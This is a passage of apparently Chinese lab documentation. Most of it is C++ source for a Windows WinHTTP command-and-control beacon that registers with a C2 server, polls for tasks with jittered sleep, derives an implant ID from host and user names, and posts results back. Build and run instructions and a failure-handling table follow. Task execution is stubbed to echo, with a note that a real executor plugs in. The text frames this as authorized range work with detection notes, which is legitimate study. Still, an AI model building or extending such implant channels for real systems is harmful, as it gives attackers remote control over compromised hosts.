    data.set("status", Json::make_str("idle"));
    data.set("load", Json::make_int(0));
    if (has_last_rc) data.set("last_rc", Json::make_int(last_rc));
    b.set("data", std::move(data));
    std::string out;
    json_dump(b, out);
    return out;
}

// 校验并解析 200 响应中的 task 信封；协议违反时按对应短码退出（不重试，避免掩盖服务端错误）。
void parse_task_envelope(const std::string& body, const std::string& expected_sid, TaskInfo& task) {
    Json root;
    std::string perr;
    if (!parse_json_object(body, root, perr)) fatal(3, "E_JSON", "task envelope: " + perr);

    const Json* jv = root.find("v");
    if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) fatal(3, "E_VERSION", "task envelope v must be 1");
    const Json* jt = root.find("type");
    if (!jt || jt->type != Json::STR || jt->s != "task") fatal(3, "E_TYPE", "response is not a task envelope");
    const Json* jsid = root.find("sid");
    if (!jsid || jsid->type != Json::STR || jsid->s != expected_sid) fatal(1, "E_ARG", "task envelope sid mismatch");
    const Json* jtid = root.find("tid");
    if (!jtid || jtid->type != Json::STR || !is_hex16(jtid->s)) fatal(1, "E_ARG", "task envelope tid is not 16 lowercase hex chars");
    const Json* jseq = root.find("seq");
    const Json* jtotal = root.find("total");
    if (!jseq || jseq->type != Json::NUM || !jseq->is_int || !jtotal || jtotal->type != Json::NUM || !jtotal->is_int) {
        fatal(3, "E_FRAG", "task envelope seq/total missing or not integer");
    }
    if (jtotal->i < 1 || jtotal->i > 1024 || jseq->i < 0 || jseq->i >= jtotal->i) fatal(3, "E_FRAG", "task envelope seq/total out of range");
    if (jtotal->i != 1 || jseq->i != 0) {
        // D04 第 4.2 节：v1 任务信封始终单分片；多分片重组不在本卡骨架范围内，明确拒绝而不是只执行一部分。
        fatal(3, "E_FRAG", "multi-fragment task is not supported by this single-frame skeleton");
    }
    const Json* jenc = root.find("enc");
    if (!jenc || jenc->type != Json::STR || jenc->s != "json") fatal(1, "E_ARG", "task envelope enc must be json in v1");
    const Json* jdata = root.find("data");
    if (!jdata || jdata->type != Json::OBJ) fatal(1, "E_ARG", "task envelope data must be an object");

    const Json* jcmd = jdata->find("command");
    if (!jcmd || jcmd->type != Json::STR || jcmd->s.empty() || jcmd->s.size() > 128) {
        fatal(1, "E_ARG", "task data.command must be a 1-128 byte non-empty string");
    }
    task.tid = jtid->s;
    task.command = jcmd->s;
    task.args.clear();
    const Json* jargs = jdata->find("args");
    if (jargs) {
        if (jargs->type != Json::ARR) fatal(1, "E_ARG", "task data.args must be an array of strings");
        if (jargs->a.size() > 32) fatal(1, "E_ARG", "task data.args has more than 32 items");
        for (const auto& item : jargs->a) {
            if (item.type != Json::STR) fatal(1, "E_ARG", "task data.args item must be a string");
            if (item.s.size() > 512) fatal(1, "E_ARG", "task data.args item exceeds 512 bytes");
            task.args.push_back(item.s);
        }
    }
    task.timeout_s = 30;  // timeout_s 缺省 30 秒（D04 第 4.2 节）
    const Json* jto = jdata->find("timeout_s");
    if (jto) {
        if (jto->type != Json::NUM || !jto->is_int || jto->i < 1 || jto->i > 3600) {
            fatal(1, "E_ARG", "task data.timeout_s must be an integer in 1-3600");
        }
        task.timeout_s = static_cast<int>(jto->i);
    }
}

PollOutcome do_poll(HINTERNET hConnect, const Config& cfg, bool has_last_rc, int last_rc, TaskInfo& task,
                    int& retry_wait_ms, std::string& fail_code) {
    const std::string req_body = build_beacon_body(g_session_id, has_last_rc, last_rc);
    const ULONGLONG t0 = GetTickCount64();
    HttpResult r = http_post(hConnect, cfg, "/poll", req_body);
    const long long dur = static_cast<long long>(GetTickCount64() - t0);

    if (!r.ok) {
        const std::string code = winhttp_err_code(r.winerr);
        const int rc = rc_for_err(code);
        log_event("ERROR", "poll.error", rc, "poll request failed",
                  code + ": winhttp error " + std::to_string(r.winerr), -1, dur, cfg.remote_addr());
        if (rc == 3) fatal(3, code, "TLS certificate verification failed during poll");
        fail_code = code;
        retry_wait_ms = static_cast<int>(backoff_ms(1));
        return PollOutcome::Retry;
    }

    if (r.status == 204) {
        // 204 No Content 是正常“无任务”结果，不带响应体，不记错误；随后按 interval±jitter 休眠。
        log_event("INFO", "poll.empty", 0, "no task pending", "", 0, dur, cfg.remote_addr());
        return PollOutcome::Empty;
    }

    if (r.status == 200) {
        if (r.too_large) fatal(3, "E_FRAME", "task envelope exceeds max_frame");
        parse_task_envelope(r.body, g_session_id, task);
        g_task_id = task.tid;
        log_event("INFO", "task.recv", 0, "task envelope parsed: command=" + task.command, "",
                  static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
        return PollOutcome::Task;
    }

    // 非 200/204：错误响应体为 error 信封（顶层 err/rc，data 为说明字符串）；解析失败按状态码兜底。
    std::string ecode;
    int erc = 0;
    std::string emsg;
    if (!parse_error_envelope(r.body, ecode, erc, emsg)) {
        ecode = r.too_large ? "E_FRAME" : err_from_status(r.status);
        erc = rc_for_err(ecode);
    }
    const long long rbytes = r.too_large ? -1 : static_cast<long long>(r.body.size());

    if (r.status == 401 || ecode == "E_AUTH" || ecode == "E_PERM") {
        log_event("ERROR", "poll.error", 4, "poll authentication failed", ecode + ": http 401", rbytes, dur, cfg.remote_addr());
        fatal(4, ecode == "E_PERM" ? "E_PERM" : "E_AUTH", "poll authentication failed");
    }
    if (r.status == 404 || ecode == "E_NOT_FOUND") {
        // 会话未注册或已关闭：清空 sid 后走重新注册（重连退避由主循环处理）。
        log_event("WARN", "poll.notfound", 1, "session not found, will register again", "E_NOT_FOUND: http 404", rbytes, dur, cfg.remote_addr());
        return PollOutcome::NeedRegister;
    }
    if (r.status == 429 || ecode == "E_RATE_LIMIT") {
        // 轮询过快：优先按 Retry-After（秒）等待；没有该头时由主循环按指数退避。
        retry_wait_ms = r.retry_after_s > 0 ? r.retry_after_s * 1000 : static_cast<int>(backoff_ms(1));
        fail_code = "E_RATE_LIMIT";
        log_event("WARN", "poll.rate_limited", 2, "poll rate limited", "E_RATE_LIMIT: http 429", rbytes, dur, cfg.remote_addr());
        return PollOutcome::Retry;
    }
    if (r.status >= 500 || ecode == "E_INTERNAL" || ecode == "E_TIMEOUT") {
        // 服务端临时不可用或租约冲突：退避后重试，连续失败达上限由主循环退出 2。
        fail_code = ecode;
        retry_wait_ms = r.retry_after_s > 0 ? r.retry_after_s * 1000 : static_cast<int>(backoff_ms(1));
        log_event("WARN", "poll.error", erc, "poll temporarily rejected", ecode + ": http " + std::to_string(r.status), rbytes, dur, cfg.remote_addr());
        return PollOutcome::Retry;
    }
    // 其余 4xx（400/409/413 等）：协议、参数或帧错误，按短码分类退出。
    log_event("ERROR", "poll.error", erc, "poll rejected", ecode + ": http " + std::to_string(r.status), rbytes, dur, cfg.remote_addr());
    fatal(erc, ecode, "poll rejected: " + emsg);
    return PollOutcome::Retry;  // 不可达，仅为消除编译器警告
}

// ---------------------------------------------------------------------------
// 十二、任务骨架处理与 /result 回传
// ---------------------------------------------------------------------------
struct ResultPayload {
    int rc = 0;            // 结果帧 rc：0–4 退出码分类
    std::string err;       // 结果帧 err：与 rc 同分类的短码（成功 E_OK）
    std::string data;      // 文字结果（UTF-8）；非 UTF-8 时走 b64 编码分支
};

// 本卡只做“解析任务 + 回传结果”的链路验证，不创建进程、不执行系统命令：
// - 内置 echo：把 args 以单个空格拼成文本，rc=0、err=E_OK；
// - 其他命令：不执行，返回 rc=1、err=E_ARG 与说明文本（结果仍以 200 ack 回执，任务状态 failed）。
// 接入真正执行器（如 R-C2X-130 命令执行与管道捕获）时替换本函数即可，其余收发流程不变。
ResultPayload run_task_skeleton(const TaskInfo& task) {
    ResultPayload rp;
    if (task.command == "echo") {
        std::string out;
        for (size_t i = 0; i < task.args.size(); ++i) {
            if (i) out.push_back(' ');
            out += task.args[i];
        }
        rp.rc = 0;
        rp.err = "E_OK";
        rp.data = out;
    } else {
        rp.rc = 1;
        rp.err = "E_ARG";
        rp.data = "command execution is a stub in this skeleton; not executed: " + task.command;
    }
    log_event("INFO", "task.handled", rp.rc, "task handled by built-in skeleton", rp.err,
              static_cast<long long>(rp.data.size()), -1);
    return rp;
}

// 构造 result 信封（D03 第 3.4 节）：v/type/sid/tid/seq/total/enc/ts/rc/err/data。
// 单帧 total=1、seq=0；文本为合法 UTF-8 时 enc="utf8"，否则 enc="b64"（标准 Base64，每片独立编码）。
std::string build_result_body(const Config& cfg, const TaskInfo& task, const ResultPayload& rp, bool& used_b64) {
    Json b = Json::make_obj();
    b.set("v", Json::make_int(1));
    b.set("type", Json::make_str("result"));
    b.set("sid", Json::make_str(g_session_id));
    b.set("tid", Json::make_str(task.tid));
    b.set("seq", Json::make_int(0));
    b.set("total", Json::make_int(1));
    b.set("ts", Json::make_int(unix_now_ms()));
    b.set("rc", Json::make_int(rp.rc));
    b.set("err", Json::make_str(rp.err));
    used_b64 = !is_valid_utf8(rp.data);
    if (used_b64) {
        b.set("enc", Json::make_str("b64"));
        b.set("data", Json::make_str(base64_encode(rp.data)));
    } else {
        b.set("enc", Json::make_str("utf8"));
        b.set("data", Json::make_str(rp.data));
    }
    std::string out;
    json_dump(b, out);
    (void)cfg;
    return out;
}

// 回传结果并处理回执：200（ack，completed/failed）、202（分片未收齐，单帧骨架下不应出现）、
// 401（E_AUTH，退出 4）、404（E_NOT_FOUND，丢弃结果继续轮询）、409（E_TIMEOUT/E_FRAG，丢弃结果继续轮询）、
// 413（E_FRAME，丢弃结果继续轮询）、429/5xx（按 Retry-After 或指数退避重试，最多 kMaxResultAttempts 次）。
bool do_result(HINTERNET hConnect, const Config& cfg, const TaskInfo& task, const ResultPayload& rp) {
    bool used_b64 = false;
    const std::string body = build_result_body(cfg, task, rp, used_b64);
    if (body.size() > cfg.max_frame) {
        // 单条 result 信封超过 <MAX_FRAME>：本骨架不做多分片，按 E_FRAME 退出 3。
        log_event("ERROR", "result.too_large", 3, "result envelope exceeds max_frame",
                  "E_FRAME: envelope " + std::to_string(body.size()) + " bytes > max_frame " + std::to_string(cfg.max_frame),
                  static_cast<long long>(body.size()), -1, cfg.remote_addr());
        fatal(3, "E_FRAME", "result envelope exceeds max_frame");
    }

    for (int attempt = 1; attempt <= kMaxResultAttempts; ++attempt) {
        const ULONGLONG t0 = GetTickCount64();
        HttpResult r = http_post(hConnect, cfg, "/result", body);
        const long long dur = static_cast<long long>(GetTickCount64() - t0);

        if (!r.ok) {
            const std::string code = winhttp_err_code(r.winerr);
            const int rc = rc_for_err(code);
            log_event("ERROR", "result.error", rc, "result post failed",
                      code + ": winhttp error " + std::to_string(r.winerr), -1, dur, cfg.remote_addr());
            if (rc == 3) fatal(3, code, "TLS certificate verification failed during result post");
            if (attempt >= kMaxResultAttempts) fatal(2, code, "result post failed after retries");
            sleep_interruptible(backoff_ms(attempt));
            continue;
        }

        if (r.status == 200 || r.status == 202) {
            if (r.too_large) fatal(3, "E_FRAME", "ack envelope exceeds max_frame");
            Json root;
            std::string perr;
            if (!parse_json_object(r.body, root, perr)) fatal(3, "E_JSON", "ack envelope: " + perr);
            const Json* jv = root.find("v");
            if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) fatal(3, "E_VERSION", "ack envelope v must be 1");
            const Json* jt = root.find("type");
            if (!jt || jt->type != Json::STR || jt->s != "ack") fatal(3, "E_TYPE", "response is not an ack envelope");
            const Json* jsid = root.find("sid");
            const Json* jtid = root.find("tid");
            if (!jsid || jsid->type != Json::STR || jsid->s != g_session_id) fatal(1, "E_ARG", "ack envelope sid mismatch");
            if (!jtid || jtid->type != Json::STR || jtid->s != task.tid) fatal(1, "E_ARG", "ack envelope tid mismatch");
            const Json* jdata = root.find("data");
            if (!jdata || jdata->type != Json::OBJ) fatal(1, "E_ARG", "ack envelope data must be an object");

            if (r.status == 200) {
                // 收齐回执：data.received=true 且 data.task_state 为 completed（rc=0）或 failed（rc≠0）。
                const Json* jrec = jdata->find("received");
                const Json* jst = jdata->find("task_state");
                const bool received = jrec && jrec->type == Json::BOOL && jrec->b;
                const std::string state = (jst && jst->type == Json::STR) ? jst->s : std::string();
                if (!received || (state != "completed" && state != "failed")) {
                    log_event("WARN", "result.ack_invalid", 3, "ack envelope missing received/task_state",
                              "E_FRAME: unexpected ack data", static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
                } else {
                    log_event("INFO", "result.ok", 0, "result acknowledged: task_state=" + state, "",
                              static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
                }
            } else {
                // 202：分片未收齐（data.received_chunks / data.total）。本骨架只发单帧 total=1，正常不会出现；
                // 收到时记录告警并按已接受处理，随后继续轮询；多分片发送由 R-C2X-52/131 等卡实现。
                const Json* jrc = jdata->find("received_chunks");
                const Json* jtot = jdata->find("total");
                const std::string detail = "received_chunks=" + std::to_string(jrc && jrc->is_int ? jrc->i : -1) +
                                           " total=" + std::to_string(jtot && jtot->is_int ? jtot->i : -1);
                log_event("WARN", "result.partial", 0, "unexpected 202 for single-frame result: " + detail, "",
                          static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
            }
            return true;
        }

        // 错误状态：解析 error 信封，解析失败按 HTTP 状态码兜底。
        std::string ecode;
        int erc = 0;
        std::string emsg;
        if (!parse_error_envelope(r.body, ecode, erc, emsg)) {
            ecode = r.too_large ? "E_FRAME" : err_from_status(r.status);
            erc = rc_for_err(ecode);
        }
        const long long rbytes = r.too_large ? -1 : static_cast<long long>(r.body.size());

        if (r.status == 401 || ecode == "E_AUTH" || ecode == "E_PERM") {
            log_event("ERROR", "result.error", 4, "result authentication failed", ecode + ": http 401", rbytes, dur, cfg.remote_addr());
            fatal(4, ecode == "E_PERM" ? "E_PERM" : "E_AUTH", "result authentication failed");
        }
        if (r.status == 404 || ecode == "E_NOT_FOUND") {
            // 任务不存在（例如会话重置或任务已被清理）：丢弃本条结果，继续轮询，不退出。
            log_event("WARN", "result.notfound", 1, "result dropped: task not found", "E_NOT_FOUND: http 404", rbytes, dur, cfg.remote_addr());
            return false;
        }
        if (r.status == 409) {
            // 任务租约过期（E_TIMEOUT）或重组/状态冲突（E_FRAG）：丢弃结果，继续轮询。
            log_event("WARN", "result.conflict", erc, "result dropped: conflict", ecode + ": http 409", rbytes, dur, cfg.remote_addr());
            return false;
        }
        if (r.status == 413 || ecode == "E_FRAME") {
            log_event("ERROR", "result.too_large", 3, "result dropped: server rejected oversized frame", ecode + ": http 413", rbytes, dur, cfg.remote_addr());
            return false;
        }
        if (r.status == 429 || r.status >= 500) {
            log_event("WARN", "result.retry", erc, "result post temporarily rejected", ecode + ": http " + std::to_string(r.status), rbytes, dur, cfg.remote_addr());
            if (attempt >= kMaxResultAttempts) fatal(2, ecode, "result post rejected after retries");
            const long long wait_ms = r.retry_after_s > 0 ? static_cast<long long>(r.retry_after_s) * 1000 : backoff_ms(attempt);
            sleep_interruptible(wait_ms);
            continue;
        }
        // 其余 4xx：请求参数或协议错误，按短码分类退出。
        log_event("ERROR", "result.rejected", erc, "result rejected by server", ecode + ": http " + std::to_string(r.status), rbytes, dur, cfg.remote_addr());
        fatal(erc, ecode, "result rejected: " + emsg);
    }
    return false;
}

// ---------------------------------------------------------------------------
// 十三、主循环：注册 -> /poll -> 解析任务 -> /result -> Sleep(interval±jitter) -> 回到 /poll
// ---------------------------------------------------------------------------
int run(HINTERNET hSession, Config& cfg) {
    HINTERNET hConnect = nullptr;
    auto close_connect = [&]() {
        if (hConnect) {
            WinHttpCloseHandle(hConnect);
            hConnect = nullptr;
        }
    };

    long long polls_done = 0;
    bool has_last_rc = false;
    int last_rc = 0;
    int consec_fail = 0;

    while (!g_stop) {
        // WinHttpConnect 指定目标服务器（逻辑连接句柄）；真正的 TCP/TLS 连接由请求按需建立与复用。
        if (!hConnect) {
            const std::wstring host_w = utf8_to_wide(cfg.c2_host);
            hConnect = WinHttpConnect(hSession, host_w.c_str(), static_cast<INTERNET_PORT>(cfg.c2_port), 0);
            if (!hConnect) {
                fatal(2, "E_NET", "WinHttpConnect failed: winhttp error " + std::to_string(GetLastError()));
            }
        }

        // 会话 ID 为空时先注册（POST <URI>/register，独立 JSON 对象，Bearer 鉴权）。
        if (g_session_id.empty()) {
            do_register(hConnect, cfg);
            consec_fail = 0;
        }

        TaskInfo task;
        int retry_wait_ms = 0;
        std::string fail_code;
        const PollOutcome outcome = do_poll(hConnect, cfg, has_last_rc, last_rc, task, retry_wait_ms, fail_code);

        if (outcome == PollOutcome::Retry) {
            // 超时 / 连接失败 / 429 / 5xx：指数退避或按 Retry-After 等待后重试；连续失败达上限退出 2。
            ++consec_fail;
            if (consec_fail >= kMaxConsecutiveFailures) {
                fatal(2, fail_code.empty() ? std::string("E_NET") : fail_code, "poll failed after consecutive retries");
            }
            sleep_interruptible(retry_wait_ms > 0 ? retry_wait_ms : backoff_ms(consec_fail));
            continue;
        }
        if (outcome == PollOutcome::NeedRegister) {
            // 404：会话失效。清空 sid/tid，退避后回到注册；连续多次仍 404 按 E_NOT_FOUND 退出 1。
            ++consec_fail;
            if (consec_fail >= kMaxConsecutiveFailures) fatal(1, "E_NOT_FOUND", "session not found after re-register retries");
            g_session_id.clear();
            g_task_id.clear();
            sleep_interruptible(backoff_ms(consec_fail));
            continue;
        }

        consec_fail = 0;

        if (outcome == PollOutcome::Task) {
            // 解析出的任务交给本卡骨架处理（只支持内置 echo，不执行系统命令），再 POST <URI>/result 回传。
            const ResultPayload rp = run_task_skeleton(task);
            has_last_rc = true;
            last_rc = rp.rc;
            (void)do_result(hConnect, cfg, task, rp);
            g_task_id.clear();
        }
        // outcome == Empty（204）或 Task 已回传：完成一轮轮询。
        ++polls_done;
        if (cfg.max_polls > 0 && polls_done >= cfg.max_polls) {
            log_event("INFO", "beacon.stop", 0, "max polls reached");
            break;
        }

        // Sleep(interval ± jitter) 后回到下一次 WinHttpOpenRequest；Ctrl+C 时在分片边界退出。
        const long long sleep_ms = compute_sleep_ms(cfg.beacon_interval, cfg.jitter);
        log_event("DEBUG", "beacon.sleep", 0, "sleep until next poll", "", -1, sleep_ms, cfg.remote_addr());
        sleep_interruptible(sleep_ms);
    }

    close_connect();
    if (g_stop) log_event("INFO", "beacon.stop", 0, "stopped by signal");
    return 0;
}

}  // namespace

int main(int argc, char** argv) {
    SetConsoleCtrlHandler(ctrl_handler, TRUE);
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--help" || a == "-h") {
            print_usage();
            return 0;
        }
    }
    try {
        Config cfg = load_config(argc, argv);
        log_event("INFO", "beacon.start", 0, "beacon starting", "", -1, -1, cfg.remote_addr());

        // 第一步：初始化 WinHTTP 会话（同步模式；UA 固定为 CSKF-Lab-Beacon/1.0）。
        // WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY 在 Windows 8.1+ 使用系统/用户代理设置。
        HINTERNET hSession = WinHttpOpen(kUserAgent, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                         WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) {
            fatal(2, "E_NET", "WinHttpOpen failed: winhttp error " + std::to_string(GetLastError()));
        }
        // 设置解析/连接/发送/接收超时（毫秒）；0 或 -1 表示无限等待，这里不使用无限等待。
        if (!WinHttpSetTimeouts(hSession, kResolveTimeoutMs, kConnectTimeoutMs, kSendTimeoutMs, kReceiveTimeoutMs)) {
            const DWORD e = GetLastError();
            WinHttpCloseHandle(hSession);
            fatal(2, "E_NET", "WinHttpSetTimeouts failed: winhttp error " + std::to_string(e));
        }

        const int rc = run(hSession, cfg);
        WinHttpCloseHandle(hSession);
        return rc;
    } catch (const Fatal& f) {
        log_event("ERROR", "fatal", f.code, f.msg, f.err);
        return f.code;
    } catch (const std::exception& e) {
        log_event("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL");
        return 2;
    }
}
```
条件：仅在已授权隔离靶场或本地回环环境对自研 D04 服务端运行；运行前设置 `CSKF_AUTH_TOKEN`，不把令牌写入源码或提交记录；自签测试证书必须先让测试机信任，程序本身不跳过证书校验。
检测/噪声：产生周期性的 HTTPS `POST` 请求（`/register` 仅一次或会话失效后重发，`/poll` 每轮一次，`/result` 仅任务后）与高频日志；检测观测见「对应检测观测」，库内规则需按环境白名单核对误报。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /DUNICODE /D_UNICODE /DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\" /DCSKF_C2_PORT_DEFAULT=8443 HTTP轮询WinHTTP.cpp winhttp.lib shlwapi.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；源码内也有 `#pragma comment(lib, "winhttp.lib")` 与 `shlwapi.lib`，输出 `HTTP轮询WinHTTP.exe`，编译产物不提交）。

静态检查与验证说明：本机 PATH 中没有 MSVC `cl`，**未用 `cl` 编译**；改用 MinGW-w64 `g++ 16.1.0` 以 `-std=c++17 -Wall -Wextra` 做语法与链接检查通过，并在系统临时目录用去掉 `WINHTTP_FLAG_SECURE` 的临时明文变体对回环模拟服务端（Python 标准库 `http.server`）跑通“注册 → 204 空轮询 → 任务 `echo` → 200 ack completed → 任务 `whoami` → 200 ack failed → `--max-polls 3` 退出 0”，同时核对参数错误退出 1、缺令牌退出 1、连接被拒连续退避后退出 2、日志为合法 JSON Lines；临时文件已删除，未入库。**未在隔离靶场对按 D04 实现的 HTTPS 服务端实测**，证据状态为「文档核对」。

隔离靶场运行示例（Bash；先把 `<...>` 换成本机靶场值，令牌只在当前 shell 会话临时设置）：`export CSKF_AUTH_TOKEN="$(openssl rand -hex 16)"`（服务端同步配置同一令牌）后执行 `./HTTP轮询WinHTTP.exe --max-polls 2 2>beacon.jsonl`；服务端队列为空时预期第一轮 `poll.empty`，用 D04 的 `POST <URI>/operator/tasks` 入队 `echo` 任务后下一轮应出现 `task.recv` 与 `result.ok`（`task_state=completed`），2 轮后进程退出 0。自检只使用回环 `127.0.0.1` 与自签测试 CA；`openssl` 仅用于生成测试令牌，不写进任何文件。

## 预期行为与失败分支

正常链路：加载配置（`config.loaded`，令牌固定写 `auth_token=***`）→ `WinHttpOpen`/`WinHttpSetTimeouts`/`WinHttpConnect` → `POST <URI>/register` 返回 `200` 与 `{v:1, sid, interval, jitter, max_frame, server_ts, lease_seconds}`，客户端采用服务端回显的 `interval`/`jitter`/`max_frame`（`register.ok`）→ `POST <URI>/poll`（`beacon` 信封）返回 `204`（`poll.empty`）或 `200` + `task` 信封（`task.recv`）→ 任务处理（`task.handled`）→ `POST <URI>/result` 返回 `200` + `ack` 信封（`result.ok`，`task_state=completed` 或 `failed`）→ 按 `interval ×（1 ± jitter/100）` 休眠（`beacon.sleep`，`duration_ms` 为本次休眠毫秒数）→ 回到 `WinHttpOpenRequest`。`rc≠0` 的结果仍以 `200 ack` 回执，服务端把任务记为 `failed`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 未知命令行参数、缺值、`--max-polls` 非非负整数、数字格式错 | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 立即退出 | 1 | `E_ARG` |
| 配置文件带 BOM、非 UTF-8、超过 1 MiB、JSON 畸形、重复键、顶层非对象 | 立即退出 | 3 | `E_JSON` |
| JSON 字段类型不符（如 `c2_port` 写成字符串）、`CSKF_*` 数字解析失败 | 立即退出 | 3 | `E_VERIFY` |
| 缺 `auth_token`、令牌长度/字符集非法、`c2_host`/`uri` 格式非法、数值越界 | 立即退出 | 1 | `E_ARG` |
| TLS 证书不受信任/主机名不匹配（`ERROR_WINHTTP_SECURE_FAILURE`） | 不重试，立即退出 | 3 | `E_VERIFY`（`register.error`/`poll.error`/`result.error`） |
| DNS 解析失败、连接被拒、连接重置（`ERROR_WINHTTP_NAME_NOT_RESOLVED`、`ERROR_WINHTTP_CANNOT_CONNECT`、`ERROR_WINHTTP_CONNECTION_ERROR` 等） | 指数退避 2s/4s/8s/16s/32s（上限 60s）重试；连续 5 次失败退出 | 2 | `E_NET` |
| 请求/响应超时（`ERROR_WINHTTP_TIMEOUT`，由 `WinHttpSetTimeouts` 的 5s/5s/10s/15s 触发） | 同上传退避重试；连续 5 次失败退出 | 2 | `E_TIMEOUT` |
| `/register` 返回 `401` 或 `error` 信封 `E_AUTH`/`E_PERM` | 不重试，立即退出 | 4 | `E_AUTH`/`E_PERM`（`register.rejected`） |
| `/register` 返回 `429`/`5xx` | 按 `Retry-After`（1–300s）或退避等待，最多 5 次后退出 | 2 | 按 `err` 或状态码兜底 |
| `/register` 返回其他 `4xx`（`400`/`404`/`409`/`413`） | 立即退出 | 按短码分类 | 按 `error` 信封 `err`（解析失败用状态码兜底） |
| `/poll` 返回 `204` | 正常：无任务，记录 `poll.empty` 后休眠 | — | `rc=0` |
| `/poll` 返回 `200` 但响应体不是合法 JSON/信封字段缺失或非法 | 立即退出，不重试 | 3 或 1 | `E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`（`seq`/`total` 越界或多分片）、`E_ARG`（`sid`/`tid`/`enc`/`command`/`args`/`timeout_s` 非法） |
| `/poll` 返回 `404` 或 `E_NOT_FOUND` | 清空 `sid` 与 `task_id`，退避后重新 `/register`；连续 5 次仍 404 退出 | 1（达上限时） | `E_NOT_FOUND`（`poll.notfound`） |
| `/poll` 返回 `429` | 按 `Retry-After` 或退避等待后重试，不立即退出 | — | `E_RATE_LIMIT`（`poll.rate_limited`） |
| `/poll` 返回 `503`/`5xx`/`E_INTERNAL`/`E_TIMEOUT` | 按 `Retry-After` 或退避重试；连续 5 次失败退出 | 2 | 按 `err`（`poll.error`） |
| `/poll` 返回其他 `4xx`（`400`/`409`/`413`） | 立即退出 | 按短码分类 | 按 `error` 信封 `err` |
| `/result` 未发出前单条信封超过 `<MAX_FRAME>` | 本卡不分片，立即退出 | 3 | `E_FRAME`（`result.too_large`） |
| `/result` 返回 `200`（`ack` 中 `received=true`，`task_state=completed`/`failed`） | 记录 `result.ok`，继续下一轮 | — | `rc=0` |
| `/result` 返回 `200` 但 `ack` 缺少 `received`/`task_state` | 记 `result.ack_invalid` 告警，继续轮询 | — | `WARN` |
| `/result` 返回 `202`（分片未收齐） | 单帧 `total=1` 下不应出现；记 `result.partial` 告警后继续轮询 | — | `WARN` |
| `/result` 返回 `401`/`E_AUTH`/`E_PERM` | 立即退出 | 4 | `E_AUTH`/`E_PERM` |
| `/result` 返回 `404`/`E_NOT_FOUND`、`409`/`E_TIMEOUT`/`E_FRAG`、`413`/`E_FRAME` | 丢弃本条结果（记 `result.notfound`/`result.conflict`/`result.too_large`），继续轮询 | — | 对应短码 |
| `/result` 遇到超时/连接失败/`429`/`5xx` | 按 `Retry-After` 或退避重试，最多 3 次；仍失败退出 | 2 | `E_NET`/`E_TIMEOUT`/`E_RATE_LIMIT`/`E_INTERNAL` |
| 控制台 Ctrl+C / Ctrl+Break | 休眠分片（每片 ≤200ms）边界置停止标志，关闭句柄后退出 | 0 | `beacon.stop` |
| 达到 `--max-polls N` | 完成第 N 轮 `/poll`（含任务回传）后退出 | 0 | `beacon.stop` |

保留的差异与边界（按 D03 第 8.3 节写明，不自行新增字段）：

- 需求行写“GET 拉取任务”，D04 定义 `/poll`、`/result` 均为 `POST`；本卡按 D04 用 `POST <URI>/poll` 与 `POST <URI>/result`，行内 `<URI_GET>`/`<URI_POST>` 的映射见上表。`/register` 使用独立 JSON 对象，不是信封。
- 本卡只处理单分片：`task` 信封必须是 `seq=0`、`total=1`、`enc="json"`，收到 `total>1` 直接按 `E_FRAG` 退出 3；`result` 固定 `seq=0`、`total=1`，超过 `<MAX_FRAME>` 不降片而是退出 3；`202` 只记告警。多分片任务/结果与分片降级留给 R-C2X-52、R-C2X-131 等卡；不执行 `enc` 为 `utf8`/`b64` 的任务 `data`。
- 不使用 D04 的长轮询 `?wait=<秒>`：单次 `/poll` 等待不超过接收超时，之后按 `interval ± jitter` 休眠（D04 第 4.4 节要求不得用长轮询代替休眠）。
- 任务处理是骨架：只有 `echo` 有实际输出，其他命令返回 `rc=1`、`err=E_ARG` 并由服务端记为 `failed`；不执行任何系统命令，不调用 `CreateProcess`。
- `implant_id` 由主机名与用户名经 FNV-1a 派生为 `imp-<16 位十六进制>`，同一靶机重启复用同一 `sid`（D04 第 3.3 节），不是 CSPRNG 标识；仅适用于隔离靶场。
- `WinHttpOpen` 使用 `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY`（Windows 8.1+ 使用系统/用户代理设置，见官方文档）；回环地址通常不在系统代理内，若靶场要求强制直连可改为 `WINHTTP_ACCESS_TYPE_NO_PROXY`。程序不读取 `<PROXY_URL>`，代理认证与 PAC 细节留给 R-C2X-67。
- 证书校验使用系统信任库，不自带 `<TLS_CA>`/`<TLS_PIN_SHA256>`/`<INSECURE>` 参数；自签靶场需把测试 CA 导入测试机信任库，导入与移除见 R-C2X-57 与 D04 第 9 节。
- 日志固定输出到 `stderr`，不读 `log_file`/`log_level`（这两个占位符不在本卡列表内）；程序不写任何磁盘文件，只读配置文件。

## 对应检测观测

以下为写卡时按官方文档与库内检测资料整理的观测点；本卡未在真实网络或 EDR 下采集，具体事件字段与命中条件需在隔离靶场按 D15/D16 核对后回填。

